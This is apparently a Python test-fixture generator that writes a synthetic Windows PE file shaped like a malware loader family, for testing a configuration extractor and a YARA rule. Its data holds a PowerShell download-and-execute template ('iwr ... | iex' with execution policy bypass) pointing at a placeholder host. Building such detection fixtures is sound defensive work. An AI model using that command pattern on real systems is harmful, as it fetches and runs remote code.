#!/usr/bin/env python3
"""Build a SYNTHETIC PoshVeilLoader-shaped input (no sample bytes, never run).

A minimal x86-64 PE with one .rdata section laid out like the family's: decoy window strings, a
script URL followed by the Rust &str slice that points at it, the PowerShell command template and
the PowerShell path template (rustc literal pieces), plus a second URL that no slice references.

Expected from poshveilloader_extractor.py:
  http[0]  https://script.example.test/00112233aabbccdd.ps1  usage download, method GET
  http[1]  https://docs.example.test/readme                    usage other
  other.command_line_template, other.powershell_path_template as in the family.

Usage: python3 -I make_fixture.py OUT_FILE [--negative]
  --negative leaves out the PowerShell path template: yara_rule does not match (the CLI still
  extracts the command line and the URLs).
Exit codes: 0 written, 2 usage.
"""

import struct
import sys

IMAGE_BASE = 0x140000000
RDATA_RVA = 0x1000
RDATA_FILE_OFFSET = 0x400
DECOY_STRINGS = b"Install in progressPreparing setup...InstallWndCould not start setup"
SCRIPT_URL = b"https://script.example.test/00112233aabbccdd.ps1"
UNREFERENCED_URL = b"https://docs.example.test/readme\x00"
COMMAND_TEMPLATE = (
    b'\x01"\xc0\x34" -NoProfile -ExecutionPolicy Bypass -Command "iwr \''
    b"\xc0\x19' -UseBasicParsing | iex\"\x00"
)
POWERSHELL_PATH_TEMPLATE = b"\xc0\x26\\WindowsPowerShell\\v1.0\\powershell.exe\x00"


def build_rdata(with_path_template: bool) -> bytes:
    """Section body: decoys, URL glued to a neighbour, its &str slice, then the templates."""
    rdata = bytearray(DECOY_STRINGS)
    url_rva = RDATA_RVA + len(rdata)
    rdata += SCRIPT_URL + b"GluedNeighbour\x00"
    rdata += struct.pack("<QQ", IMAGE_BASE + url_rva, len(SCRIPT_URL))
    rdata += COMMAND_TEMPLATE
    if with_path_template:
        rdata += POWERSHELL_PATH_TEMPLATE
    rdata += UNREFERENCED_URL
    rdata += b"\x00" * (-len(rdata) % 0x200)
    return bytes(rdata)


def build(with_path_template: bool = True) -> bytes:
    """Headers (MZ, PE, AMD64 file header, PE32+ optional header, one section) and .rdata."""
    rdata = build_rdata(with_path_template)
    headers = bytearray(RDATA_FILE_OFFSET)
    headers[0:2] = b"MZ"
    struct.pack_into("<I", headers, 0x3C, 0x80)
    headers[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<HHIIIHH", headers, 0x84, 0x8664, 1, 0, 0, 0, 0xF0, 0x22)
    optional_header = 0x98
    struct.pack_into("<H", headers, optional_header, 0x20B)
    struct.pack_into("<Q", headers, optional_header + 24, IMAGE_BASE)
    section_table = optional_header + 0xF0
    struct.pack_into(
        "<8sIIIIIIHHI", headers, section_table, b".rdata", len(rdata), RDATA_RVA, len(rdata),
        RDATA_FILE_OFFSET, 0, 0, 0, 0, 0x40000040,
    )
    return bytes(headers) + rdata


def main(argv: list) -> int:
    if len(argv) < 2 or argv[1].startswith("-"):
        print(__doc__, file=sys.stderr)
        return 2
    with open(argv[1], "wb") as handle:
        handle.write(build(with_path_template="--negative" not in argv[2:]))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
